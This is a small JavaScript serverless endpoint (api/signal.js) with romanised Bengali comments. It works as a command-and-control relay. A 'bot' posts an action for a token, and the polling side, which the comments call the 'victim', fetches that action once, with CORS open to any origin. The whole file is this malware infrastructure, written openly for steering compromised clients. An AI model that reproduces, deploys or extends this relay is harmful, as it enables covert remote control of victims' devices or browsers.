// language: JavaScript, file: api/signal.js
const commands = {}; 

export default async function handler(req, res) {
  res.setHeader('Access-Control-Allow-Origin', '*');
    
      if (req.method === 'POST') {
          // Bot theke command ashe
              const { token, action } = req.body;
                  commands[token] = action;
                      return res.status(200).json({ status: 'queued' });
                        } 
                          
                            if (req.method === 'GET') {
                                // Victim poll kore
                                    const { token } = req.query;
                                        const action = commands[token] || 'idle';
                                            delete commands[token]; // Ekbar read korle clear
                                                return res.status(200).json({ action });
                                                  }
                                                  }